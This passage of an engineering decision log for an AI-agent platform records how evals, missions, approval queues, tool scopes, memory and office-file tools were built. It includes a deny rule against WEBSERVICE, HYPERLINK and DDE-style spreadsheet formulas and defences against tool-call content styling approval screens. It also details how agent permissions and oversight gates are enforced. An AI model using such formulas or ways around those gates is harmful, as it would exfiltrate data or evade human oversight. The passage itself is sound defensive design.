own autonomy, but `tools_node` writes it to `metadata['intents']` instead of
calling `interrupt()`, then per `EvalSuite.gated_calls` either **runs** the
call (default, the user's choice — so evaluating a mailbox agent really sends
mail) or **blocks** it (answered as declined; benchmark guardrail suites
install as `block`, because they exist to prove the gate fires). Questions are
a tool: `ask_user` (`chat/tools/ask.py`, `ALWAYS_AVAILABLE`) records the
question plus the assumption the agent proceeds on and, in an eval (or any
run with `can_ask=False`), never blocks — so the eval measures the real
unattended behaviour. (Since 2026-09-25 it *pauses* where someone can answer;
see "Boss, manager, workhorses".) `collect_intents` merges both onto
`AgentRun.intents`, `output_data['intents']` and `EvalResult.intents`; graders
`asked_question` / `requested_approval` read them, and `paused_for_approval` /
`asked_when_ambiguous` accept them. **Test data is generated, never trusted
unreviewed**: `eval/generator.py` has the *judge* model draft cases from the
agent's config (graders from an allow-list needing no fixtures; a case naming a
tool the agent lacks is rejected; each category gets its deterministic anchor)
and turns real runs + feedback into cases; both save **drafts**
(`is_active=False`, `needs-review`) the runner skips until accepted on
`/evals` — **accepting happens on the Evals page only**, never from chat (user decision, 2026-09-24). Built out in the next section (`EVAL_ENVIRONMENTS_PLAN.md`: judge-built test worlds; expected answers set by the judge only). A worker delegated *from* an eval run
(`invoke_subagent`, `run_agent`, `start_tasks`) inherits `caller='eval'` and
the eval's gated-call policy through `chat/tools/agents.py::worker_caller`
(2026-09-28) — it used to run as `orchestrator`, so it could pause on an
approval nobody answers and its cost counted against the real spend cap. In a
world eval the delegation tools are withheld anyway; this matters for cases run
outside a world. Tests: `eval/tests/test_eval_mode.py`,
`eval/tests/test_delegated_eval_workers.py`.

## H-031 · A mission is a chain of detached runs (2026-09-28)

Area: pattern  
Files: MissionsSection.tsx, missions/service.py::after_run, missions/sweep.py::sweep, missions/tests/test_mission_sweep.py

**A mission is a chain of detached runs (2026-09-28).** The mission loop had
never been connected: the sweep passed `mission_id=` to
`start_agent_run_and_wait`, which did not take it (so every launch raised),
`missions/service.py::after_run` had no caller, the mission tools read
`context['mission_id']` that nothing set, and the sweep waited for each run, so
production never ran it. Now `missions/sweep.py::sweep` does two passes.
**Settle**: a mission whose `current_execution_id` names a finished run is read
back once (`complete_mission` / `wait_for` from the trace, todos, spend) and
`after_run` decides done / waiting / next / paused; a failed or timed-out run
goes to `after_failed_run` instead (a failed run's empty plan would otherwise
read as "no open todos" = done), which retries after 10 minutes and pauses after
three runs without progress; a paused run (it asked a question) is left until it
ends — resume keeps its execution id. **Launch**: due missions are claimed by a
conditional UPDATE (two sweeps start one run) and started **detached** with
`caller='mission'` and the plan in the goal; a refusal (spend cap, not
unattended) pauses the mission with the reason. `mission_id` rides
`start_agent_run` → `ExecutionLog.mission` → `TurnContext.mission_id` → the
tool context, and a resumed run reads it back from its log. It runs in
`PERIODIC_JOBS` every `MISSION_SWEEP_SECONDS` (120); Celery and
`manage.py run_missions` call `run_mission_sweep()`, which waits. The Activity
page's Missions section has Pause/Resume again (`MissionsSection.tsx`); resume
re-arms the wake and resets `no_progress_runs`. Still open:
nothing wakes a waiting mission on its *event* — only its timeout does. Tests:
`missions/tests/test_mission_sweep.py`.

## H-032 · An eval runs inside a world the judge built (2026-09-24)

Area: pattern  
Files: /, /.eval/, /eval, Backend/docs/EVAL_ENVIRONMENTS_PLAN.md, agents/, eval/generator.py::generate_world, eval/sim/, eval/tests/test_environments.py, test_drive_web_worlds.py, test_eval_chat.py, test_kb_worlds.py, test_sim_worlds.py

**An eval runs inside a world the judge built (2026-09-24).**
`EvalWorld` is one fake situation per suite (brief, surfaces, fixtures,
planted facts), versioned — regenerating mints a new version and never edits
the one old sweeps ran on (`EvalRun.world_version`; cases name their version
and stale ones are kept but never swept). `eval/environment.py::
EvalEnvironment` is built per attempt and handed to `run_agent` as
`environment=` (duck-typed — `agents/` must not import `eval`): the file
scope roots at the attempt folder under the hidden `/.eval/` tree whatever
`fileAccess` says, `kb_scope` is the world's hidden raw KB, `AgentToolbox.
dispatch` answers simulated tools from fixtures, and tools with no simulator
are withheld from `descriptors` and refused at dispatch — fail closed, so
"Record and run" is safe by construction and an eval never touches real data
or real services. Simulators (`eval/sim/`: mail, calendar, drive, web) are
pure and deterministic, mirror the real tools' result shapes field for field
(pinned by a coverage test that fails when a native tool gains no simulator),
and record every call; `GradeContext.env` carries their snapshots to the
`env_*`/`cited` state graders, and `EvalResult.env_changes` carries the
what-changed panel. Generation (`eval/generator.py::generate_world`) is
facts → fixtures → coverage check → cases → blind solve → blind verify →
prove (deterministic checks pass on the ideal outcome and fail on the
untouched world, the work-tier rule) → drafts; the expected answer is the
judge's only, and `reference` tells `llm_judge` the answer instead of a
rubric. All five model-derived write paths go through `eval/api.py::
save_cases`, so chat ("test my invoice agent", `generate_eval_world` with
its judge-cost approval note, run imports, `/eval` storing the question as
the goal) only ever makes drafts. Tests: `eval/tests/test_environments.py`,
`test_kb_worlds.py`, `test_sim_worlds.py`, `test_drive_web_worlds.py`,
`test_eval_chat.py`. Plan: `Backend/docs/EVAL_ENVIRONMENTS_PLAN.md` (E-1–E-5
built; E-6 paid proof runs still need the user's go-ahead).

## H-033 · ...and it tests the agent that really runs (review fixes, 2026-09-25)

Area: pattern  
Files: .eval/, eval/recovery.py, eval/sim/notify.py, eval/tests/test_world_isolation.py, mcp_integration/native.py::native_server_ids

**...and it tests the agent that really runs (review fixes, 2026-09-25).**
The first build evaluated a *stronger* agent than the real one: simulated
connector tools skipped `native_call_allowed`, the only place the connector
scope is checked, and `dispatch` simulated before the per-tool deny — so a
"Gmail, read-only" agent could send and use Calendar in its eval. Now
`native_call_allowed` waives only the *live-card* check for a simulated tool
(server id from `mcp_integration/native.py::native_server_ids`) and keeps the
scope, `dispatch` simulates **last**, after every check a real call passes,
and `surfaces_for_agent` builds only the connectors in scope. Four more:
`ALWAYS_AVAILABLE` is not all safe — reminders, dashboards and the run list
touch the owner's real account — so a world keeps `EVAL_SAFE_ALWAYS` and
simulates `notify_user` (`eval/sim/notify.py`); hidden world KBs are filtered
by `inference.models.visible_knowledge_bases` in the builder and template
pickers, refused by `validate_knowledgeBases`, and the `.eval/` name is
reserved; **only world generation stamps `world_version`** — imports and
added cases run *outside* the world (`for_attempt` returns None for a
versionless case) because they describe the agent's real situation; and a
sweep pins the world it opened with (`runner._pinned_world`). The blind
solve/verify are matched **by case id**, not list position. World generation
is **detached** (`api.start_world_generation`: 202, row `generating` →
`draft`|`failed`, owner notified, stale rows failed by `eval/recovery.py`)
because five reasoning-model calls outlast a request; worlds no longer need
file access. Tests: `eval/tests/test_world_isolation.py`.

## H-034 · A queue you can answer, and a question worth answering (2026-09-05)

Area: pattern  
Files: agents/tests/test_hitl_inbox.py, agents/{id}/approve/, chat/tests/test_tool_approval.py::RequestPlumbingTests

**A queue you can answer, and a question worth answering (2026-09-05).**
The row existed and the ping worked; the two things a person does with them
did not. **`respond_to_hitl` resumed nothing** — it set `status`, wrote
`responded_at` and returned 200, its own comment deferring the resume to
`agents/{id}/approve/`, a route the Inbox has never called. So answering was a
dead end that looked like a working screen: the toast said "Response sent", the
row left the queue, the ladder stood down because nothing is pending any more,
and the agent stayed parked on its `interrupt()` with the one person who could
have rescued it now told it was handled. It runs `agent_approve`'s three steps
through `agent_approve`'s own functions, because a second write path is a
second place for the ownership check and the resume to drift apart. Three
things carry it: the `status='pending'` filter is the **only** guard against
the socket and the Inbox both answering, and it had never been exercised
because nothing resumed; **closing the row is unconditional while resuming is
not**, so a clarification or a row predating `context_data['thread_id']` closes
rather than 500s; and a resume that raises is **logged, not surfaced** — the
decision is already recorded and the user has no second copy of it to send.
Alongside it, `options` was written as `[{label, value}]`, typed `string[]`,
and rendered as `{opt}` — React refuses an object as a child, so the detail
pane went into the error boundary for every genuine request, which is why the
screen was never seen working. Chat's **Deny** was the same shape of bug one
floor down: `clearPendingToolCall()` and nothing else, so the graph stayed
parked and the model was never told it had been refused, while
`reject_tool_call` had existed since agent runs got that exact asymmetry
closed. Tests: `agents/tests/test_hitl_inbox.py`,
`chat/tests/test_tool_approval.py::RequestPlumbingTests`.

## H-035 · A tool call is rendered once, on the server

Area: pattern  
Files: chat/tests/test_describe.py, chat/tests/test_turn_output_e2e.py, chat/tools/describe.py::describe_call

**A tool call is rendered once, on the server.** Four surfaces ask a user to
approve one — the chat card, the Inbox, a notification row, a device push —
and each improvised from the raw name and the raw arguments, because nothing
ever turned a call into a sentence. That is one missing layer, not four bugs:
a renderer holding `mcp__7__send_email_ab12cd34` and a dict of unknown shape
can only print them, which is what `JSON.stringify(args, null, 2)` was.
`chat/tools/describe.py::describe_call` is that layer, and it is **synchronous
and does no I/O** for the reason `mcp_reads_only` next door is — the naming a
connection *does* need a row, so `describe_call_async` resolves it at the two
places that pause a run, both already async and already waiting on a human, and
hands it down. A renderer never looks anything up. Three refusals are the
design. It **never renders markup**: values are third-party text and the Inbox
passes `message` through `MarkdownMessage`, so a call's own contents must not
be able to style the screen asking to get past it. It **redacts on the key's
name**, eagerly, because a false positive costs one field that is still in the
raw disclosure while a false negative writes a live credential into a
notification row that lives for ever. And it **shows a shape, not a payload** —
a 4,000-word body is described as "1,180 words", since quoting it pushes the
recipient off the screen. The raw pair still ships to the card behind a closed
disclosure: that view is what an engineer needs when the sentence is wrong, and
is not what the person deciding should read first. Tests:
`chat/tests/test_describe.py`, and `chat/tests/test_turn_output_e2e.py` for the
frame a client actually receives — a unit test on the function cannot catch a
frame that carries nothing to render.

## H-036 · `data` is routing, and routing is not for the reader

Area: pattern  
Files: lib/nextPath.ts

**`data` is routing, and routing is not for the reader.** `NotificationsTab`
printed `JSON.stringify(notification.data)` under every row whenever it was
non-empty — thread ids, session ids, request ids, and for a chat approval the
raw tool arguments. None of it was chosen; it was on screen because nobody had
decided what to show. Two keys are genuinely for the reader (`action_url`,
`pending_count`) and the rest stays in the record, so an unrecognised payload
renders a title and a message and **nothing more** — the correct answer, not a
fallback. `action_url` is matched against a small allow-list rather than linked
directly: it is server-written today, but a link built from a stored value is
exactly the shape that becomes an open redirect the first time a writer starts
echoing something a user supplied, which is the trap `lib/nextPath.ts` already
documents.

## H-037 · Chat is the orchestrator, and it holds only basic tools (2026-09-25)

Area: pattern  
Files: /, /api/chat/execute-tool/, chat/tests/test_orchestrator_scope.py, chat/tools/__init__.py, test_orchestrator_scope.py::SharedDispatcherTests

**Chat is the orchestrator, and it holds only basic tools (2026-09-25).**
Chat cannot be configured the way a subagent can — no grants, no scopes, no
per-tool permissions — so it was the widest reach in the product with the
fewest controls. Now it reads, plans and delegates, and everything that
writes, sends, publishes, renders or spends is a subagent's job, where the
user configured what it may touch. `chat_orchestrator_allowed`
(`chat/tools/__init__.py`) is the rule: `effect="read"` tools,
`ALWAYS_AVAILABLE`/`RETRIEVAL_TOOLS` infrastructure, and
`CHAT_ORCHESTRATOR_EXTRA` (delegation, `create_agent`/`update_agent`,
`remember_about_user`/`forget_about_user`, `start_mission`); MCP tools are cut
to names `looks_read_only` accepts. Enforced at both doors —
`get_available_tools` withholds, and **`execute_chat_tool`** refuses with
`ORCHESTRATOR_REFUSAL`, which tells the model to find a specialist and pass
findings by file rather than retry. The dispatch check lives in
`execute_chat_tool` and **never in `execute_tool`**: `AgentToolbox.dispatch`
ends in `execute_tool` after its own grant checks, so putting it there
refuses every subagent the very tools chat now hands it (the first cut did
exactly that; `test_orchestrator_scope.py::SharedDispatcherTests` pins it).
The direct `/api/chat/execute-tool/` endpoint stays on `execute_tool` — a
person is the caller there, and it keeps its own approval refusal.
`CORE_RULES` 8 (files) and 12 (connected accounts) describe the manager role;
rule 12 stays static, because a *list* of connections changes and would belong
in `build_context_update` (the clock trap). **Adding a critical tool to
`CHAT_ORCHESTRATOR_EXTRA` undoes the design** — give it a grant instead.
Tests: `chat/tests/test_orchestrator_scope.py`.

## H-038 · The row is the queue; the notification is the ping

Area: pattern  
Files: agents/agent/hitl.py, agents/hitl/pending/, chat/turn/agent.py::_require_approval, notifications/signals.py, notifications/tests/test_agent_notifications.py

**The row is the queue; the notification is the ping.** The reminder engine
(escalation ladder, hourly nudge, daily digest) was built, tested and
*unreachable*: **nothing outside the test suite had ever created a
`HITLRequest`** — the DAG supervisor did, and it went with the DAG product. So
`agents/hitl/pending/` always answered empty, `notifications/signals.py` never
armed a schedule, and a paused agent produced only a socket frame plus one
ad-hoc `Notification` written by `chat/turn/agent.py::_require_approval`. That
is what the builder's toggle was apologising for with *"Coming soon — you'll be
notified for now even if this is off"*: `guardrails['notifyOnHitl']` was the
third dead switch of its kind, after `allowUnattended` and `connectors`.
`agents/agent/hitl.py` is the missing write — `open_request` from
`stream._approval_requested`, `resolve_request` from the approve and reject
views — and one row lights up everything already there. Four things it has to
hold. **`notifyOnHitl` gates delivery, never the write**: a suppressed row would
take the pause out of the Inbox and leave the run unanswerable, turning a
notification preference into "abandon this run". **Opening is idempotent** on
`(execution, node_id=call_id)`, because `interrupt()` re-runs the node from the
top and two rows would mean two ladders nudging about one question.
**Resolution happens before `resume_agent_run`**, which reopens the log — close
it after and the lookup races the resume, leaving an answered question nudging
for ever. And the **digest is deliberately unfiltered** while the pushes are
not: `reminders.pending_for_nudges` drops opted-out agents from escalation and
the hourly nudge, but the once-a-day roll-up reads `HITLRequest` directly,
because a summary that hides pending work is worse than no summary. That filter
is spelled as three positive `Q` alternatives rather than
`exclude(...=False)` — on a JSON key path `NOT (key = False)` is NULL when the
key is absent, so the obvious spelling silences exactly the agents that never
opted out. Chat is untouched: it has no `ExecutionLog`, so `TurnContext.
approval_queue` stays False and it keeps its inline notification. Tests:
`notifications/tests/test_agent_notifications.py`.

## H-039 · HITL reminders escalate, then back off

Area: pattern  
Files: agents/scheduler.py::PERIODIC_JOBS, notifications/reminders.py, notifications/tests/test_reminders.py, ws/hitl/

**HITL reminders escalate, then back off:** an unanswered `HITLRequest` is nudged at +0, +1h and +1d and then left alone; `notifications/reminders.py` also runs an opt-in hourly nudge and a daily digest at a per-user local time. The channels are split on purpose — escalation and hourly are device-only (`ws/hitl/` → browser notification), and **email belongs to the digest alone**, hard-capped at one per calendar day by `NotificationPreference.last_digest_sent_on`. One sweep drives all three, run by the in-process scheduler loop (`agents/scheduler.py::PERIODIC_JOBS`, which is how production runs it) and reachable both as the Celery beat task `notifications.sweep_hitl_reminders` and as `manage.py send_hitl_reminders`, because local dev runs without Redis and a beat-only design would silently never fire. Tests: `notifications/tests/test_reminders.py`.

## H-040 · A cap is enforced against the number the run actually records

Area: pattern  
Files: agents/spend.py::rupees_for, agents/tests/test_agent_runtime.py::SpendCapTests, agents/tests/test_regressions.py::AgentStatsTests, workflow_backend/thresholds.py

**A cap is enforced against the number the run actually records.** `spendCapRupees` was compared against `ExecutionLog.credits_used` — a column no code path has ever written — so the guardrail was a no-op and the agent list showed every agent a spend of zero. `tokens_used` is the only usage figure a run writes, so both readers now go through `agents/spend.py::rupees_for` (one blended rate, `RUPEES_PER_MILLION_TOKENS` in `workflow_backend/thresholds.py`, rounded *up* so no run is free). The rate is deliberately not a per-model price table: the cap is a blast-radius control, not billing, and a table that must be kept current per model would be neither right nor maintained. The point is that the number the UI displays and the number `check_guardrails` refuses on are the same number — before this they were the same *column*, and it was the wrong one. Tests: `agents/tests/test_agent_runtime.py::SpendCapTests`, `agents/tests/test_regressions.py::AgentStatsTests`.

## H-041 · A rename that leaves string arguments behind is invisible until it 500s

Area: pattern  
Files: agents/tests/test_regressions.py, agents/views/conversations.py, agents/views/hitl.py

**A rename that leaves string arguments behind is invisible until it 500s.** `Workflow` → `SubAgent` left `select_related('execution__workflow')` in `agents/views/hitl.py` and `workflow_id=` in `agents/views/conversations.py`'s `.create()`. Neither is reachable by a type checker, neither had a test, and both broke live frontend call sites on every request. Same class as the LEFT JOIN in `_with_stats`: `Count('id')` alongside a `filter=Q(hitl_requests__isnull=True)` counts execution×approval pairs, so one run with three approvals reported as three runs and triple the spend — an aggregate whose join nobody read. Regressions for all of these live in `agents/tests/test_regressions.py`, grouped by the mistake rather than by module.

## H-042 · A grant says whether, a scope says which — and `mcp` had only the first

Area: pattern  
Files: agents/tests/test_connector_scope.py

**A grant says whether, a scope says which — and `mcp` had only the first.**
`tool_grants['mcp']` was a boolean, so an agent holding it was handed every
connection the *account* owned: an inbox-triage agent could also post to Slack,
write Notion pages and read the calendar, and 70+ tool descriptors rode every
turn. The autonomy ladder could not help — it decides whether a call is
*paused*, never whether the tool should have been in the toolbox at all. So
`agent_context['connectors']` is now the second axis, exactly as
`sandbox['fileAccess']` is to `fileOps`: the grant says *may it reach
connectors*, the selection says *which ones*. Four things make it hold. It
stores **`MCPServer` ids**, not names — the old field was a hardcoded set of six
presentation slugs (`'gdrive'`, `'photos'`) that had drifted from the catalogue
in both directions and that nothing on the run path ever read, and a closed list
in code cannot work here for the same reason MCP tool names cannot be
allow-listed: a user's own server is a row, minted after the file was written.
It is enforced at **both doors** — `AgentToolbox.descriptors` narrows what is
offered and `mcp_server_allowed` re-checks at dispatch, because a model names
tools it saw in an earlier turn and "we didn't advertise it" is not access
control. The selection is **intersected with what the user can see** rather than
trusted, so a deleted or switched-off connection can only ever take tools away,
never resolve one an agent's stale config still remembers. And **empty means
unrestricted** — the field sat in the builder long before anything read it, so
enforcing it must not silently strip the toolbox of every agent that never made
a choice; that is the trap `kb_scope_for` documents, and migration `0021` clears
the legacy slugs rather than mapping the four that would resolve, because
mapping them would newly *narrow* agents that have always run wide. Tests:
`agents/tests/test_connector_scope.py`.

## H-043 · A grant says whether, a scope says which — and the last two got their

Area: pattern  
Files: agents/connector_scope.py, agents/tests/test_connector_scope.py, agents/tests/test_delegation_scope.py

**A grant says whether, a scope says which — and the last two got their
second half (2026-09-03).** `mcp` had a *connection* scope but nothing finer, so
choosing a mailbox handed over sending and deleting along with reading; the only
thing in between was `permissions.looks_read_only`, which decides whether a call
*pauses*, not whether the tool is in the toolbox — and `autonomy: full` or an
unattended schedule removes it. `agents/connector_scope.py` adds the third
question as a **mode per connection** (`all` | `read` | `selected`) rather than a
stored list of names, because MCP names are minted at runtime by a third party: a
renamed tool would silently narrow the agent and a new one would silently widen
it. `read` is therefore *derived* per turn from the tool's own name, and
`selected` is intersected with the live catalogue, deny-by-default on additions.
Enforced at both doors — `AgentToolbox.descriptors` passes a `tool_filter` into
`get_openai_tool_descriptors` (the only place original names exist; everything
downstream sees the encoded form) and `mcp_call_allowed` re-checks at dispatch,
returning *why* it refused, because a model told only "denied" retries until the
iteration cap ends the run. Both stored shapes are read for ever: a bare id is
`all`, so no migration and no existing agent narrows. `subAgents` was the same
gap one floor up and worse — `search_agents` and `run_agent` filtered on
`user_id` alone, so a delegating agent could run *every* agent on the account,
including ones holding grants it had been refused; `agent_context['delegatesTo']`
is its scope, carried on `TurnContext` exactly like `kb_scope`. Tests:
`agents/tests/test_connector_scope.py`, `agents/tests/test_delegation_scope.py`.

## H-044 · Five knobs were exposed and five retired in the same change (2026-09-03)

Area: pattern  
Files: /, agents/stock.py, eval/api.py::grade_execution, logs/revisions.py::RETIRED_KEYS

**Five knobs were exposed and five retired in the same change (2026-09-03).**
`description`, `tags`, `status`, `output_schema` and `fanout` were all read by
the runtime and settable only through Django admin or `agents/stock.py` — the
first is what a delegating agent reads to choose, and the last two are what the
design leans on for "an agent that can only return prose cannot stand in for a
coded tool". Going the other way: `workdir`, `venv` and `useOrgContext` were
stored, validated, round-tripped and read by nothing (the `cpu`/`memoryMb` story
again); `egress` was read once, to add a sentence to the system prompt, and its
two wider values could never have been honoured on a sidecar with no network, so
the sentence is now unconditional; and `trigger` is derived from whether a
schedule exists, which was the only rule it ever carried. `reviewAgent` is
retired (`logs/revisions.py::RETIRED_KEYS`; the decision went the other way —
no wiring to `eval/api.py::grade_execution`).

## H-045 · A switch the user flips has to be the switch the runtime reads

Area: pattern  
Files: chat/tools/disabled_tools_for, tools_config/tests/test_config.py

**A switch the user flips has to be the switch the runtime reads.** Tools are
code and stay code, so what a user configures is *which of them exist for their
workspace* and *how much each is allowed to return* — `tools_config.ToolConfig`,
one row per (user, tool), where **an absent row is the code default**. That is
the whole design: a fresh `migrate` yields zero rows, "reset to default" is a
DELETE rather than a second notion of what default means, and a row that has
drifted back to the defaults is deleted on save so a changed default still
reaches everyone who once opened the panel. Enforcement is deliberately *not*
in that app: `chat/tools/disabled_tools_for` is the single read, consulted by
`get_available_tools` (chat), `AgentToolbox.descriptors` (agents) and
`execute_tool` (both) — the last one because a model will name a tool it saw
earlier in the transcript, and "we didn't offer it" is not a switch. A failed
read means *nothing* is off, never everything: a cache miss must not strip a
running agent's toolbox. The knobs are declared in one table
(`settings_schema.TOOL_SETTINGS`, integers with a floor, ceiling and default)
and read at the one line in each tool that used to hold a constant, and a test
fails if a declared knob is never read — a control that moves nothing is the
same lie as a switch that writes an unread row. `LOCKED_TOOLS` cannot be
switched off because our own prompts name them (`read_tool_output`,
`recall_context`): an escape hatch nobody can open is worse than none. This is
a *second* axis from the per-agent grants, and the page says so — a grant
decides what one agent may reach, this decides what exists to be granted.
Tests: `tools_config/tests/test_config.py`.

## H-046 · Personalisation needed a substrate before it needed a prompt (2026-09-04)

Area: pattern  
Files: core/memory.py, core/tests/test_memory.py

**Personalisation needed a substrate before it needed a prompt (2026-09-04).**
`UserProfile` holds tier and credits; `ChatSession.memory_enabled` replays one
conversation. Nothing anywhere answered *what do I know about this person*, so
an assistant told to personalise could only re-derive it from the current
transcript — the context curation folds away on a long run and discards
entirely between sessions. `core.UserMemory` + `core/memory.py` is that store:
flat text, not a schema, because the useful facts ("prefers code first", "works
in IST") are a shape nobody can enumerate in advance and a schema would put
every new kind of fact behind a migration. The risk it carries is not failure
but *filling* — every fact rides in every future system prompt — so: an exact
repeat is a **touch, not an insert** (and a touch protects it from eviction,
since a fact that keeps coming up is evidently worth keeping), caps are **per
category** so a burst of project facts cannot evict who the user is, eviction is
by least-recently-**used**, and the rendered block is cut on **whole lines**
because half a sentence about someone reads as a fact and can be flatly wrong.
It goes in `build_system_message`, a deliberate exception to the clock rule:
session-stable is the bar for a cached prefix, and this changes only when a fact
is written. Agents **read it and cannot write it** — the tools are chat's alone,
so a scheduled run is personalised without being able to rewrite the person
while nobody is watching. Tests: `core/tests/test_memory.py`.

## H-047 · Memory exists so the user never says the same thing twice (2026-09-28)

Area: pattern  
Files: PROMPT_AND_MEMORY_PLAN.md, core/memory.py::_select

**Memory exists so the user never says the same thing twice (2026-09-28).**
That purpose is now what the code optimises for (`PROMPT_AND_MEMORY_PLAN.md`
Phase 2). The block was cut after sorting categories by *name*, so `context`
("Anything else") filled the 1,500 characters before `profile` ("Who they
are") was reached — the opposite of the per-category cap's intent.
`core/memory.py::_select` now fills in `CATEGORY_PRIORITY` order
(`profile, preference, project, context`), **one fact per category per round**,
skipping a fact that does not fit rather than stopping, under
`MAX_PROMPT_CHARS = 2_000`. It is the one selection both `for_prompt` and the
Memory tab read (`in_prompt` on `GET /api/memory/`), so "stored but not shown"
on screen is exactly what the model is missing. A repeat is matched by
`normalise` (case, spacing, end punctuation), in `remember` and `forget`
alike; deeper near-duplicates are the model's job, so `remember_about_user`
returns the category's other facts. Correcting the paragraph above: eviction
is by least recently **saved**, not used — tracking reads would cost a write
on every turn. The block opens with its purpose ("do not ask for it again")
for chat and agents both; agents see it labelled read-only.

## H-048 · An agent can be built by describing it, through the same door as the builder

Area: pattern  
Files: chat/tests/test_authoring.py, chat/tools/authoring.py

**An agent can be built by describing it, through the same door as the builder.**
`chat/tools/authoring.py` (`create_agent`, `update_agent`) writes through
`AgentSerializer` — same validation, same `apply`, same `sync_schedule`, same
revision — because a second write path is a second place to forget the ownership
checks on knowledge bases, connections and delegation targets, and those checks
are the only reason a config is safe to accept from a model at all. Two walls,
both invisible from the tool schema and both tested. They are **chat tools and
nothing else**: in no `GRANT_TOOLS` value and not `ALWAYS_AVAILABLE`, so an
agent holding `subAgents` cannot mint a worker with grants it was itself refused
— which would make every grant a suggestion while depth and budget bounds went
on holding. They were **`sensitive`** (the user approved every proposed
configuration); since 2026-09-25 they run without asking — the orchestrator
staffs its own team, and a worker's *actions* still meet its own gates at run
time (see "Boss, manager, workhorses"). `allowUnattended` is writable for a
reason worth keeping — the serializer already refuses a schedule without it, so
the pair is validated together; withholding it would not have been safer, only
broken. The writable set is a fraction of the serializer's: spend caps, run
limits and context toggles stay the builder's, because a model has no basis for
choosing a spend cap and a wrong one is either a surprise bill or a run that
dies half-way. Tests: `chat/tests/test_authoring.py`.

## H-049 · A chart is data, not markup (2026-09-04)

Area: pattern  
Files: chat/tests/test_charts.py, components/content/ChartArtifact.tsx, src/lib/__tests__/chartScale.test.ts

**A chart is data, not markup (2026-09-04).** `render_html_artifact` could
always draw one, and that was the problem: it asked a model to be a rendering
engine, in a frame with no network so no chart library can load, so every chart
was hand-authored SVG and every chart looked like a different product — labels
off the edge, dark mode from memory, the same question twice giving two
designs. `render_chart` takes `{kind, title, series}` and
`components/content/ChartArtifact.tsx` owns every visual decision. Three things
follow. The **caps are the palette's, not a budget's**: the categorical ramp is
a fixed validated order of eight hues, so a ninth series is *refused* (an
invented hue is one nobody checked under colour-vision deficiency), and scatter
caps at three because it compares every pair at once rather than neighbours —
and both refuse rather than truncate, since a silently dropped series is a
chart quietly wrong about its subject and the model can be told to fold the
tail into "Other". **A gap is not a zero**: a non-numeric `y` stays `None` all
the way to the renderer, which breaks the line, because a line drawn through a
hole invents a measurement. And the **spec is stored, never a picture**, so a
reopened conversation redraws with today's component. The palette was validated
against this app's real surfaces; light mode fails 3:1 on three hues, which is
why the table view exists — identity never rests on colour alone. There is
deliberately **no plotting library in the sandbox**: `execute_python` computes
and hands numbers to `render_chart`, so there is one renderer and one design
system rather than a second path producing PNGs nobody can restyle. Tests:
`chat/tests/test_charts.py`, `src/lib/__tests__/chartScale.test.ts`.

## H-050 · An office file is a spec our code renders, not code the model writes

Area: pattern  
Files: /, Backend/docs/SPECIALIST_AGENTS_PLAN.md, chat/tests/test_office.py, chat/tools/office.py, eval/office_files.py, eval/tests/test_office_graders.py, inference/tests/test_vfs_binary.py, inference/versions.py, office/, office/themes.py, src/lib/__tests__/officeSpec.test.ts

**An office file is a spec our code renders, not code the model writes
(2026-09-19).** `render_deck`, `render_workbook` and `render_document`
(`chat/tools/office.py`, rendering in `office/`) take slides / sheets / blocks and produce real `.pptx`,
`.xlsx` and `.docx` files with python-pptx, xlsxwriter and python-docx, in-process
— the `render_chart` rule one level up: the model says what each slide says and
which of ten layouts says it, and `office/themes.py` (three themes, the chart
palette) decides everything visual. Five things carry it. **Bytes live on the
row's own `Document.file`** through `vfs.write_binary` — the storage uploads use,
at a server-derived path — with the extracted text in `content_text` (so
`find_files`/`read_file` still work) and the spec in `metadata.spec` (so the
browser can preview a slide it cannot parse from bytes); `write_file` now refuses
binary extensions, and `edit_file` refuses a binary. **They only create**: a taken
name becomes `name (2).ext`, and `overwrite` replaces the file **in place**
(same document id) after keeping what it held as a version
(`inference/versions.py`), which is why they are `effect="reversible"` and *not*
`sensitive` — chat does not ask before making a deck. **Formulas stay formulas**:
`=` starts one, `{r}` is "this row", `totals: true` writes `SUM`, and
WEBSERVICE/HYPERLINK/DDE-style formulas are refused. **Limits refuse, never
shrink** — a slide over its bullet or character cap comes back as "split it",
because auto-fitting is how a deck grows a 9-point slide. And **a chart on a slide
takes exactly `render_chart`'s spec** (`charts.build_spec` is now public), drawn
as a native, editable PowerPoint chart; a Word file gets the chart's data as a
table, and says so. Agents reach them through a new **`office` grant**, which like
`fileOps` needs a `fileAccess` scope to save into. `run_agent` now hands the
caller's write folder to the run it starts, as `invoke_subagent` already did, so a
specialist can answer with a path. The benchmark grades the real files: the
`work-office` suite and `eval/office_files.py`, whose `xlsx_value` *evaluates*
formulas through an AST-whitelisted evaluator, so typed-in totals fail even when
right. Plan and the phases after this one: `Backend/docs/SPECIALIST_AGENTS_PLAN.md`.
Tests: `chat/tests/test_office.py`, `inference/tests/test_vfs_binary.py`,
`eval/tests/test_office_graders.py`, `src/lib/__tests__/officeSpec.test.ts`.

## H-051 · The apps are applications now, in six phases (2026-09-25)

Area: pattern  
Files: /, /apps/:appId, Backend/docs/OFFICE_SUITE_PLAN.md, eval/office_files.py, inference/importers.py, inference/tests/test_drafts.py, inference/tests/test_formulas.py, inference/tests/test_import.py, inference/tests/test_previews.py, inference/tests/test_versions.py, lib/docSpec.ts, lib/history.ts, office/edit.py, office/formulas.py, office/sheets.py, src/hooks/__tests__/appTabs.test.ts, src/lib/__tests__/docSpec.test.ts, src/lib/__tests__/filePreview.test.ts, test_sheets.py

**The apps are applications now, in six phases (2026-09-25).**
`Backend/docs/OFFICE_SUITE_PLAN.md` — no external office server (2–4 GB RAM
against 913 MB, AGPL), so MIT/Apache editor libraries inside our own apps,
and agent tools editing the same real files. **A: frame + safety net.**
`/apps/:appId` runs full-screen in `AppFrame` (no Topbar/Sidebar/BottomNav)
under one `AppBar` (home, app switcher, click-to-rename, File menu, save
status); tabs per app in `sessionStorage` with `?file=` active; a collapsible
file panel (drawer on phones); an in-app Save/Don't-save/Cancel dialog fed by
editors registering `save()` through `SaveContext` (never `window.confirm`).
`DocumentVersion` keeps what every overwrite replaced (5-minute per-source
coalescing, last 25, nothing over 25 MB; failing to keep one never fails the
save); `write_binary(overwrite)` replaces in place so an open file never
disappears; `write_file`/`edit_file` go through `save_text`, which also fixed
agent edits never reaching downloads. Export (`FORMATS` drives route, menu
and tool alike) covers docx→pdf/md/txt, md/txt→pdf/docx, pptx→pdf, xlsx↔csv;
`file_versions` is read, `restore_file_version` sensitive, `export_file`
reversible-never-overwrites, all in `fileOps`. Tests:
`inference/tests/test_versions.py` (its Word→PDF case once failed empty —
